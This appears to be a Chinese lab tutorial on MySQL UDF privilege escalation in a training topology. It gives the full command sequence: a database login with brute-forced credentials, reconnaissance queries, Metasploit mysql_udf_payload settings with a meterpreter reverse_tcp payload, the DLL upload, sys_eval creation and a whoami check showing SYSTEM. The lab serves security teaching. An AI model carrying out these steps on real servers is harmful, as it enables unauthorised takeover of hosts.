---
title: "MySQL UDF 提权"
date: 2026-05-23T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "提权"]
description: "通过使用Metasploit的udfpayload模块成功上传DLL文件，并使用MYSQL调用UDF文件进行提权，了解并掌握如何使用MYSQL UDF提权原理。"
---

## 【实验目的】

通过使用Meatasploit的udf_payload模块成功上传DLL文件，并使用MYSQL调用UDF文件进行提权，了解并掌握如何使用MYSQL UDF提权原理。

## 【知识点】

UDF提权

## 【实验原理】

**UDF (user defined function)**，即用户自定义函数。是通过添加新函数，对MySQL的功能进行扩充。其为mysql的一个拓展接口，可以为mysql增添一些函数。比如mysql一些函数没有，使用UDF加入一些函数进去，那么就可以在mysql中使用这个函数了。

使用过MySQL的人都知道，MySQL有很多内置函数提供给使用者，包括字符串函数、数值函数、日期和时间函数等，给开发人员和使用者带来了很多方便。MySQL的内置函数虽然丰富，但毕竟不能满足所有人的需要，有时候我们需要对表中的数据进行一些处理而内置函数不能满足需要的时候，就需要对MySQL进行一些扩展，幸运的是，MySQL给使用者提供了添加新函数的机制，这种使用者自行添加的MySQL函数就称为UDF(User Define Function)。

**UDF提权**是利用MYSQL的自定义函数功能，构造特定的DLL将Mysql账号转化为系统system权限。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Kali Linux台；
- 交换机/路由：路由器 1台；
- 软件：Meatasploit；

## 【实验拓扑】

![MySQL UDF 提权：【实验拓扑】 配图 1](/images/security/sec-efc93227313d.webp)

## 【实验预期】

1.前期MYSQL配置信息搜集

2.UDF提权利用

## 【实验步骤】

#### 1.前期MYSQL配置信息搜集

#### （1）登录攻击机1-kali Linux

#### （2）连接MYSQL

登录实验拓扑图左上方的【攻击机1-kali Linux】，用户名/密码：root/com.1234。右键单击虚拟机桌面空白处，在所弹出的快捷菜单中选择【Open Terminal Here】选项，在【攻击机1-kali Linux】中打开终端窗口，如下图所示。

![MySQL UDF 提权：（2）连接MYSQL 配图 2](/images/security/sec-6beac2af503f.webp)

在攻击机1-kali Linux终端中以下命令并按下回车，远程连接目标服务器的MYSQL数据库，如下图所示。

```
mysql -umysqluser1 -puser1mysql -h 202.1.10.34
```

![MySQL UDF 提权：（2）连接MYSQL 配图 3](/images/security/sec-047a558f6b53.webp)

> 注：已知在第四单元的子任务4.4.1通过hydra工具密码爆破得知MYSQL数据库的用户名【mysqluser1】密码为【user1mysql】。
>
> 注：连接MYSQL数据库时会有些慢，需等待几分钟即可连接。
>
> 以下为mysql使用参数解释：
>
> -u=指定数据库用户名
>
> -p=指定数据库密码
>
> -h=指定远程数据库主机IP

输入以下命令并按回车，切换为mysql数据库，如下图所示。

```
use mysql;
```

![MySQL UDF 提权：（2）连接MYSQL 配图 4](/images/security/sec-277d0f63c5ad.webp)

#### （3）查看MYSQL配置信息

输入以下MYSQL查询命令并按回车，查即可看secure_file_priv的值。secure_file_priv 是用来限制 load dumpfile、into outfile、load_file() 函数在哪个目录下拥有上传或者读取文件的权限。查询结果表示secure_file_priv的值为空，可提权，如下图所示。

```
show global variables like 'secure%'; 
```

![MySQL UDF 提权：（3）查看MYSQL配置信息 配图 5](/images/security/sec-980127b3c99e.webp)

> 注：secure_file_priv的值出现以下几种情况：
>
> 1. 当 secure_file_priv 的值为 NULL ，表示限制 mysqld 不允许导入|导出，此时无法提权；
> 2. 当`secure_file_priv`的值为 `/tmp/ `，表示限制 mysqld 的导入`|`导出只能发生在`/tmp/`目录下，此时也无法提权；
> 3. 当 `secure_file_priv `的值没有具体值时，表示不对 mysqld 的导入|导出做限制，此时可提权。

输入以下MYSQL查询命令并按回车，查看plugin的值，当 plugin 的值为空时不可提权，查询结果为plugin 值为 mysql_native_password 时可通过账户连接提权，如下图所示。

```
select Host,user,plugin from mysql.user where user = substring_index(user(),'@',1);
```

![MySQL UDF 提权：（3）查看MYSQL配置信息 配图 6](/images/security/sec-29fbe302b4a0.webp)

输入以下MYSQL查询命令并按回车，查看 plugin路径，查询结果为该绝对路径是`D:\phpstudyIIS\MySQL\lib\plugin\`，如下图所示。

```
show variables like 'plugin%';   
```

![MySQL UDF 提权：（3）查看MYSQL配置信息 配图 7](/images/security/sec-efc8782d299f.webp)

### 2.UDF提权利用

#### （1）利用Metasploit上传UDF的DLL文件

右键桌面，弹出的菜单栏中选择【Open Terminal Here】，再次新建攻击机1-kali Linux终端，如下图所示。

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 8](/images/security/sec-6beac2af503f.webp)

输入`msfconsole`命令并按下回车键，进入Metasploit控制台界面，如下图所示。

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 9](/images/security/sec-8c5e255963cc.webp)

使用search命令搜索`udf_payload`模块，如下图所示。

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 10](/images/security/sec-ced23add815a.webp)

输入以下命令并按回车，使用use命令指定udf_payload模块，如下图所示。

```
use exploit/multi/mysql/mysql_udf_payload
```

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 11](/images/security/sec-b98e67bcad97.webp)

使用【options】或【show option】命令显示需填写的参数选项，本实验以【options】命令为例子输入命令并按下回车，本模块默认使用的payload为【linux/x86/meterpreter/reverse_tcp】，而本实验的目标网站是Windows系统需切换payload，如下图所示。

再次使用options命令，查看是否已设置正确，本实验还需对三个选项进行设置分别为数据库的【USERNAME】、【PASSWORD】和数据库的IP地址【RHOSTS】,如下图所示。

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 12](/images/security/sec-612d05f3c2a1.webp)

分别输入三个以下命令并按回车，设置数据库用户名密码以及数据库IP地址，如下图所示。

```
set payload windows/meterpreter/reverse_tcp
set rhosts 202.1.10.34
set username mysqluser1
set password user1mysql
```

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 13](/images/security/sec-7b59e5e0645c.webp)

再次使用options命令，查看是否已设置正确，如下图所示。

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 14](/images/security/sec-7352797acd77.webp)

输入`run`命令并按回车，开启模块运行，虽然并无session会话返回，但是已有udf的DLL文件上传至`D:/phpstudyIIS/MySQL/lib/plugin`该路径，上传的DLL文件名为【hTHzGbXQ.dll】（以实际上传的名称为准），如下图所示。

![MySQL UDF 提权：（1）利用Metasploit上传UDF的DLL文件 配图 15](/images/security/sec-8d82dbb606e6.webp)

#### （2）MYSQL调用UDF文件进行提权

回到MYSQL的终端，输入以下命令并按回车，创建的sys_eval函数，加载【hTHzGbXQ.dll】文件，如下图所示。

```
create function sys_eval returns string soname 'hTHzGbXQ.dll';
```

![MySQL UDF 提权：（2）MYSQL调用UDF文件进行提权 配图 16](/images/security/sec-37707d4cb04a.webp)

输入以下命令并按回车，查看创建的sys_eval函数，如下图所示。

```
select * from mysql.func where name = 'sys_eval';
```

![MySQL UDF 提权：（2）MYSQL调用UDF文件进行提权 配图 17](/images/security/sec-c45413533bcf.webp)

输入以下命令并按回车，使用sys_eval函数调用系统命令查看用户身份，查询结果为【nt authority\system】用户身份权限为system，如下图所示。

```
select sys_eval('whoami');    
```

![MySQL UDF 提权：（2）MYSQL调用UDF文件进行提权 配图 18](/images/security/sec-766541e9134f.webp)

## 【实验结论】

通过上述操作，使用Meatasploit的udf_payload模块成功上传DLL文件，并使用MYSQL调用UDF文件进行提权，了解并掌握如何使用MYSQL UDF提权原理，符合实验预期。
